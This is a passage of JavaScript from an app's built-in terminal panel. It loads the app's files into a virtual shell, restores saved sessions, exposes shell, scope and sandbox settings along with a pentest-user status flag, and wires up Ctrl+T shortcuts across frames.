      if (promptEl.textContent !== want) promptEl.textContent = want;
      const who = panel && panel.querySelector('#aeshellwho');
      if (who) who.textContent = shellIdentity();
    }, 1200);
    document.addEventListener('keydown', onDocKey, true);
    window.addEventListener('resize', clampGeometry);
    mcode = buildMcode();
    staged.clear();
    /* what was on screen last time comes back exactly as it was left; a shell opened for the first time starts with
       the starting text */
    const restoring = !!(savedLines && savedLines.length);
    /* Turning the VM on never signs this shell in by itself, and neither does simply opening it again: the Pentest
       user is entered from the ⟲ Restart button (with the VM running) or with `pentest`. */
    lines = restoring ? savedLines.slice() : startingLines();
    savedLines = null;
    screenCleared = !restoring;
    promptEl.style.color = userColor;
    syncChrome();
    paint();
    inp.focus();

    const banner = lines.slice();
    say('Reading the app…'); paint();
    let data = null;
    try { const r = await fetch(API + 'shell?meta=1', { cache: 'no-store' }); data = await r.json(); } catch (e) { data = null; }
    lines = banner.slice();
    if (data && data.pcShells && Array.isArray(data.pcShells.shells)) {
      pcShellsInfo = data.pcShells;
      if (!pcCwd && data.pcShells.homeDir) pcCwd = data.pcShells.homeDir;
      syncChrome();
    }
    if (!data || data.error || !Array.isArray(data.files)) {
      say('Could not read the app files' + (data && data.error ? ': ' + data.error : '.') + ' — the shell needs the app server.');
      say('');
      paint();
      return;
    }
    overlay = readOverlay();
    const files = {};
    pending.clear();
    appDirs.clear();
    let binary = 0;
    for (const entry of data.files) {
      const parts = String(entry.rel).split('/');
      for (let i = 1; i < parts.length; i++) appDirs.add(parts.slice(0, i).join('/'));
      const key = PREFIX + entry.rel;
      if (entry.text === false) { files[key] = '[binary file · ' + fmtBytes(entry.size || 0) + ']'; binary++; continue; }
      files[key] = '';                                  /* listed now, filled in as soon as its batch arrives */
      pending.set(entry.rel, { size: entry.size || 0, text: true });
    }
    applyOverlay(files);
    try {
      room = buildAppRoom(shellType, files, []);
      appRoomBackup = room;
    } catch (e) {
      say('The shell engine failed to start: ' + String(e && e.message || e)); say(''); paint(); return;
    }
    snapshot = flat(room.snapshot().tree);
    known = new Map(data.files.filter(f => f.text !== false).map(f => [f.rel, f.at]));
    sig = await currentSig();
    if (timer) clearInterval(timer);
    timer = setInterval(syncFromDisk, SYNC_MS);
    document.addEventListener('focus', syncFromDisk);
    /* the count of app files is said once, when the shell starts: a window opened again on a kept transcript would
       otherwise repeat it on every open */
    if (!restoring) {
      const n = data.files.length;
      say(n + ' paths from the app on disk — the page, the server, the tests, the desktop shell and web/vendor' +
        (binary ? ' (' + binary + ' picture, font or model shown as a marker)' : '') + '.');
      say('Contents load in the background; a file you ask for is fetched first, so nothing is ever left out for its size.');
      say('Switch shells anytime from the dropdown above, or toggle Whole PC to run commands on your entire computer.');
      say('');
    }
    syncChrome();
    paint();
    if (promptEl) promptEl.textContent = promptText();
    preloadAll();                                        /* the rest arrives without holding up a single keystroke */
  }

  /* a minimized shell is not on screen, so isOpen() is false for it: Ctrl+T and the Terminal button bring it back
     instead of closing a window nobody can see */
  window.AppShell = { open, close, isOpen: () => !!wrap && !minimized, mcode: () => mcode,
    exec: cmd => exec(cmd),
    setShell, setScope, setSandboxWorld, setSandboxDifficulty, setWatchUpdates, scrambleSandbox, loadSandboxWorld,
    sandboxState: () => ({ world: sandboxWorld, seed: sandboxSeeds[sandboxWorld], difficulty: sandboxDiffs[sandboxWorld], resolvedDifficulty: sandboxData && sandboxData.difficulty || null, data: sandboxData, unlocked: [...sandboxUnlocked] }),
    complete: (line, caret) => window.TerminalComplete ? window.TerminalComplete.resolve(line, caret == null ? String(line || '').length : caret, moundshellTabProvider()) : Promise.resolve({ items: [] }),
    state: () => ({ shell: shellType, scope: scopeMode, sandboxWorld, sandboxSeed: sandboxSeeds[sandboxWorld], sandboxDifficulty: sandboxDiffs[sandboxWorld], watchUpdates: Object.assign({}, watchUpdates), pcCwd, shells: availableShells() }),
    /* read by the Cyber VM app: who moundshell is signed in as, and whether that is the Pentest user */
    user: () => ({ open: !!wrap && !minimized, user: shellIdentity(), pentest: pentestActive(), vm: vmRunning() }) };

  /* Ctrl+T inside a frame: a key event does not cross a frame boundary, so the shortcut is installed in every
     same-origin frame the app shows (apps, previews, games, MoundHub). Library pages live on their own address and
     forward keys through web/lib-bridge.js instead. */
  function shellKeysIn(frame) {
    if (!frame || frame._aeshellKeys) return;
    let doc = null;
    try { doc = frame.contentDocument; } catch (e) { return; }
    if (!doc) return;
    frame._aeshellKeys = true;
    doc.addEventListener('keydown', e => {
      if (!(e.ctrlKey || e.metaKey) || e.altKey || e.shiftKey) return;
      if (String(e.key).toLowerCase() !== 't' && e.code !== 'KeyT') return;
      e.preventDefault(); e.stopPropagation();
      if (wrap && !minimized) close(); else open();
    }, true);
  }
  let frameScan = 0;
  function watchFrames() {
    if (frameScan) return;
    frameScan = setTimeout(() => {
      frameScan = 0;
      document.querySelectorAll('iframe').forEach(fr => {
        shellKeysIn(fr);
        if (fr._aeshellLoad) return;
        fr._aeshellLoad = true;
        /* a frame can load a new document later: its listeners went with the old one */
        fr.addEventListener('load', () => { fr._aeshellKeys = false; shellKeysIn(fr); });
      });
    }, 250);
  }
  try { new MutationObserver(watchFrames).observe(document.body, { childList: true, subtree: true }); } catch (e) { }
  watchFrames();

  /* the header button next to the gear, and the Settings entry, both open this shell (one delegated handler, so a
     click can never fire open() and close() at the same time) */
  if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', () => { }); else { }
  document.addEventListener('click', e => {
    const t = e.target && e.target.closest ? e.target.closest('#appsh, #set-appshell') : null;
    if (t) { e.preventDefault(); open(); }
  });

  /* A small handle for the rest of the app: the church guard puts Moundshroud back to the state it opens in, which
     means ending the shell session and taking the window away, not merely hiding it. */
  try {
    A.moundshell = {
      open,
      close,
      restart: restartShell,
      isOpen: () => !!wrap,
      /* the Browser hands a downloaded fake file to the shell: it lands in ~/Downloads and `cat` reads it */
      saveDownload(name, text) {
        try {
          if (!room || !room.applyFiles || !name) return false;
          const safe = String(name).replace(/[^\w.\-]+/g, '_').slice(0, 120) || 'download.bin';
          room.applyFiles({ [PREFIX + 'Downloads/' + safe]: String(text == null ? '' : text) }, []);
          return true;
        } catch (e) { return false; }
      },
      reset() { resetSession(); close(); }
    };
  } catch (e) { /* no app object: the shell still works on its own */ }

  /* Ctrl+T / ⌘T opens the moundshell from anywhere: a terminal, an input, focus mode or a fullscreen terminal — and
     closes it again when it is already open, so the same key puts the shell away. It used to stand aside whenever an
     input had focus, which is exactly where you are while typing commands; that guard is gone. Browsers reserve
     Ctrl+T for a new tab, so the desktop window is the place this shortcut lives. */
  document.addEventListener('keydown', e => {
    if (!(e.ctrlKey || e.metaKey) || e.altKey || e.shiftKey) return;
    const t = String(e.key).toLowerCase() === 't' || e.code === 'KeyT';
    if (!t) return;
    e.preventDefault();
    e.stopPropagation();
    if (wrap && !minimized) close(); else open();
  }, true);
})();
